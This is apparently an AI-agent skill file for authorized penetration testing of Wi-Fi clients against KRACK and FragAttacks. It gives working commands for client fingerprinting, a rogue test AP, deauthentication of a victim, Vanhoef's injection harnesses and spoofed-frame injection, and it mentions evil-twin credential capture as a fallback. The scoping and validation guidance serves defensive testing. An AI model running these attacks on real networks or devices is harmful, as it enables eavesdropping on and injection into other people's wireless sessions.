---
name: offensive-krack-fragattacks
description: 'Attacks WPA2/WPA3 client supplicants with the two Vanhoef families that break
  the link without recovering the PSK: KRACK (CVE-2017-13077..13088), the 4-way / group /
  FT-handshake key-reinstallation attack that forces nonce+replay-counter reset and reuses
  keystream, and FragAttacks (CVE-2020-24586/24587/24588 design flaws + CVE-2020-26139..26147
  implementation bugs) that abuse 802.11 fragmentation and A-MSDU aggregation to inject and
  exfiltrate frames. Covers krackattacks-scripts and fragattacks test harnesses, the honest
  patch reality (major OSes fixed 2017-2022, so success now lives in the embedded / IoT /
  legacy-Android long tail), and how to scope a client-side RF test. Use when the in-scope
  asset is a WPA2 supplicant on old or embedded firmware, or when validating a KRACK/FragAttacks
  CVE claim. Activates for KRACK, key reinstallation, FragAttacks, A-MSDU injection, nonce
  reuse, krack-test-client, test-fragattacks, and unpatched embedded/IoT Wi-Fi clients.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- krack
- fragattacks
- key-reinstallation
- nonce-reuse
- a-msdu
- fragmentation
- wireless
- supplicant
- ATT&CK-T1557
- ATT&CK-T1040
- ATT&CK-T1600
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1040
- T1600
related_skills:
- offensive-wpa2-psk
- offensive-wpa3-sae
- offensive-deauth-disassoc
- offensive-evil-twin
---
# Offensive: KRACK & FragAttacks

## When to Use

Use this skill when an in-scope Wi-Fi **client** (not the AP) must be assessed for the two
Vanhoef attack families that break WPA2/WPA3 confidentiality or integrity **without recovering
the PSK**:

- **KRACK (2017)** — Key Reinstallation Attacks. Replaying handshake message 3 (or the group /
  Fast-BSS-Transition / TDLS handshakes) makes the victim reinstall an already-in-use PTK/GTK,
  resetting its nonce and replay counter. Keystream reuse follows, so frames become decryptable
  and (with TKIP/GCMP quirks) forgeable.
- **FragAttacks (2021)** — three protocol **design** flaws (mixed-key/fragment-cache/A-MSDU) plus
  a dozen implementation bugs that let an attacker inject plaintext frames, poison the fragment
  cache, or smuggle an aggregated frame the client parses as its own.

Neither yields the wireless password. Both are client-supplicant bugs, so the **high-value target
is a device with a slow patch cadence**: embedded OEM gear (cameras, PoS, SCADA HMIs), pre-8
Android, no-name IoT, smart bulbs/toys. Modern Win11 / iOS 16+ / Android 13+ / hostapd ≥ 2.10
supplicants are mitigated — assess them to confirm, not to expect a hit.

**Authorization:** these tests need a rogue/controlled AP and usually a deauth to force the victim
onto it. RF radiates past the target's walls and client-side deauth is forbidden by many rules of
engagement. Confirm the exact client MAC, the physical area, and that active RF is in written scope.

## Prerequisites

- Two monitor-mode-capable adapters recommended (one for the rogue AP, one for injection);
  Vanhoef's tooling documents specific chipsets (Atheros AR9271, some MediaTek). A card whose
  driver mis-handles injection produces false negatives.
- `hostapd` (2.9/2.10 for the test AP), `aircrack-ng` (aireplay-ng), `wireshark`/`tshark`.
- Vanhoef's harnesses: `git clone https://github.com/vanhoefm/krackattacks-scripts` and
  `git clone https://github.com/vanhoefm/fragattacks`.
- The victim's exact model + firmware/OS build — this is what decides applicability.

## The Patch-Reality Gate (read first — non-negotiable)

**A patched supplicant is not vulnerable, and a CVE number is a hypothesis, not a result.** This is
the grounding discipline: do not report KRACK/FragAttacks unless the test harness shows the specific
vulnerable behaviour against the specific in-scope client.

**NOT a finding:**
- A device that merely *matches* a CVE by OS/firmware version. Vendors backport fixes silently;
  version banners lie.
- The harness printing "test started" or a deauth landing — that is setup, not exploitation.
- A KRACK run where the client refuses to reinstall (accepts the retransmitted M3 without
  resetting the nonce). That is the fix working.
- "WIPS saw Vanhoef's frames" — detection of the tool is not exploitation of the client.

**IS a finding:**
- `krack-test-client.py` reporting the client reinstalled the key / reused an IV for a named
  CVE variant, with the captured reused-keystream frames.
- `test-fragattacks.py` reporting a specific test **VULNERABLE** (e.g. a plaintext-injected frame
  reaching the client, or an A-MSDU/fragment-cache attack succeeding).
- A demonstrated consequence: a decrypted frame, or an injected frame the client acted on
  (DNS/HTTP redirect).

If the client is modern and patched, say so plainly and pivot — an evil-twin captive portal or a
server-side target is usually more productive than chasing a mitigated 2017 bug.

## Workflow

### Step 1 — Fingerprint the client and estimate patch likelihood
```bash
# Passive: catch the client's probe requests / capabilities to pin OS + vendor
sudo airodump-ng wlan0mon --band abg --output-format pcap -w client_recon
# In tshark, read the supplicant's model/OS hints and supported ciphers
tshark -r client_recon-01.cap -Y "wlan.fc.type_subtype==0x04" \
  -T fields -e wlan.sa -e wlan.ssid -e wlan.tag.oui
```
Map the OUI + observed device to a firmware/OS build. Embedded/legacy → proceed; a current
mainstream OS → expect mitigation and set the client's expectation accordingly.

### Step 2 — Stand up the controlled test AP
KRACK's client test needs the victim to associate to an AP **you** run so the harness can replay
the handshake message. The repo ships a `hostapd` config; clone the target SSID:
```bash
cd krackattacks-scripts
# The repo builds a patched hostapd used only to drive the reinstallation test
./krackattack/build.sh
# Bring up the test network (SSID/channel from the target); see krackattack/hostapd.conf
```

### Step 3 — Force the client over, then run the KRACK client test
```bash
# Evict from the real AP so it re-associates to the test AP (scope permitting; PMF blocks this)
sudo aireplay-ng --deauth 5 -a <REAL_BSSID> -c <CLIENT_MAC> wlan0mon

# Run Vanhoef's client test against the connected supplicant
sudo ./krackattack/krack-test-client.py --interface wlan0mon
# Reports per-variant: reinstallation of the pairwise key, group key, or IV reuse
```
Read the harness verdict per CVE variant — it names which handshake reinstalls (4-way / group /
FT) and whether the client reused an IV. That verdict, not the version, is the finding.

### Step 4 — Run the FragAttacks suite
```bash
cd ../fragattacks
# ~12 tests; run against the client while it is associated to the test AP
sudo ./research/fragattack.py wlan0mon ping --inject           # baseline injection sanity
sudo ./research/fragattack.py wlan0mon ping-frag-sep           # fragment-cache handling
sudo ./research/fragattack.py wlan0mon amsdu-inject            # A-MSDU aggregation abuse
sudo ./research/fragattack.py wlan0mon eapol-inject            # plaintext frame before auth
```
Each test prints whether the client is **VULNERABLE** or handled the frame correctly. Run the
full documented matrix and record each variant separately.

### Step 5 — Demonstrate consequence, not just the flag
```bash
# For a VULNERABLE injection variant, inject a frame the client will act on and observe it:
#   e.g. a spoofed ICMP/DNS response; capture the client's reaction to prove impact.
sudo tshark -i wlan0mon -Y "wlan.sa==<CLIENT_MAC> || wlan.da==<CLIENT_MAC>" -w proof.pcap
```
Turn a "test says vulnerable" into a decrypted or acted-upon frame. That evidence is what
separates a real finding from a lab artifact.

## KRACK vs FragAttacks CVE Reference

| CVE / variant | Family | Mechanism | Impact |
|---|---|---|---|
| CVE-2017-13077/78 | KRACK | Reinstall pairwise (PTK) key in 4-way handshake | Keystream reuse → decrypt/forge |
| CVE-2017-13079/80 | KRACK | Reinstall group (GTK/IGTK) key | Broadcast/multicast replay + decrypt |
| CVE-2017-13082 | KRACK | Reinstall key in FT (802.11r) handshake | Same, no deauth needed on FT |
| CVE-2020-24588 | FragAttacks (design) | A-MSDU flag not authenticated → subframe smuggling | Inject arbitrary packets |
| CVE-2020-24587 | FragAttacks (design) | Mixed-key fragment cache reassembly | Exfil/reuse of cached fragments |
| CVE-2020-24586 | FragAttacks (design) | Fragment cache not cleared on (re)connect | Cross-session fragment reuse |
| CVE-2020-26139..26147 | FragAttacks (impl) | Accept/forward plaintext frames, non-consecutive PN | Plaintext injection, DoS |

## Validation Gate (before reporting)

1. **What did you actually do?** Name the harness verdict (`krack-test-client.py` variant X =
   vulnerable, or `fragattack.py <test>` = VULNERABLE) AND the demonstrated consequence
   (a decrypted frame, an injected frame the client acted on). A version match is not a finding.
2. **What does the victim lose?** KRACK = confidentiality/integrity of that client's session
   (decrypt/forge for the affected key cycle) — not the PSK, not other clients by default.
   FragAttacks = frame injection / limited exfil. State the real, scoped blast radius, not "WPA2
   broken".
3. **Reproducible in scope?** The exact client build reproduces it, the test AP + channel are as
   recorded, PMF status is noted, and a second operator can repeat it from these steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Key reinstallation** | Forcing a supplicant to re-install an in-use PTK/GTK, resetting its nonce and replay counter |
| **Nonce reuse** | The consequence of reinstallation — same key + same nonce = reusable keystream |
| **Message 3 replay** | The KRACK trigger: retransmitting handshake M3 so the client reinstalls |
| **A-MSDU** | Aggregated MAC Service Data Unit; its unauthenticated flag is the CVE-2020-24588 hole |
| **Fragment cache** | Per-connection store of received fragments; FragAttacks reuse/poison it |
| **Plaintext injection** | Impl bugs (T1557) where a client accepts unencrypted frames in a protected net |

## Tools & Systems

- **krackattacks-scripts (krack-test-client.py)** — drives the reinstallation test against a client
- **fragattacks (fragattack.py)** — the ~12-test design+impl suite for fragmentation/aggregation
- **hostapd** — the controlled test AP both harnesses stand up
- **aireplay-ng** — deauth to force the client onto the test AP (where PMF allows)
- **tshark / wireshark** — capture the reused-keystream or injected frames as proof
- **airodump-ng** — passive client + capability fingerprinting to estimate patch state

## Common Pitfalls

- **Reporting off a CVE-to-version map.** Backported fixes are invisible in banners; only the
  harness verdict against the real client counts.
- **A bad injection NIC.** Many cards silently mangle injected frames, producing false negatives —
  validate injection with the harness's own sanity test first.
- **Deauthing a PMF-required client.** 802.11w-protected management frames drop your deauth, so the
  client never roams to your test AP and KRACK setup fails silently.
- **Confusing "test ran" with "client vulnerable."** Read the per-variant verdict; setup output is
  not exploitation.
- **Claiming PSK recovery.** Neither family reveals the passphrase — say "session decrypt/inject",
  not "Wi-Fi cracked".
- **Testing one unit and generalizing.** Firmware revisions within a model differ; scope the exact
  build you tested.

## Related Skills & Chains

- **offensive-wpa2-psk** — the PSK path these attacks deliberately do *not* need; use it when the
  goal is the passphrase, not a client-session break.
- **offensive-deauth-disassoc** — the client-eviction primitive that forces association to the test
  AP (only where PMF is not required).
- **offensive-wpa3-sae** — WPA3 + mandatory PMF mitigates most of this family; pivot there when the
  target is modern.
- **offensive-evil-twin** — the pragmatic pivot when the client is patched: captive-portal
  credential capture instead of a protocol break.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public research:
Vanhoef & Piessens, "Key Reinstallation Attacks" (CCS 2017) and Vanhoef, "Fragment and Forge:
Breaking Wi-Fi Through Frame Aggregation and Fragmentation" (USENIX Security 2021).*
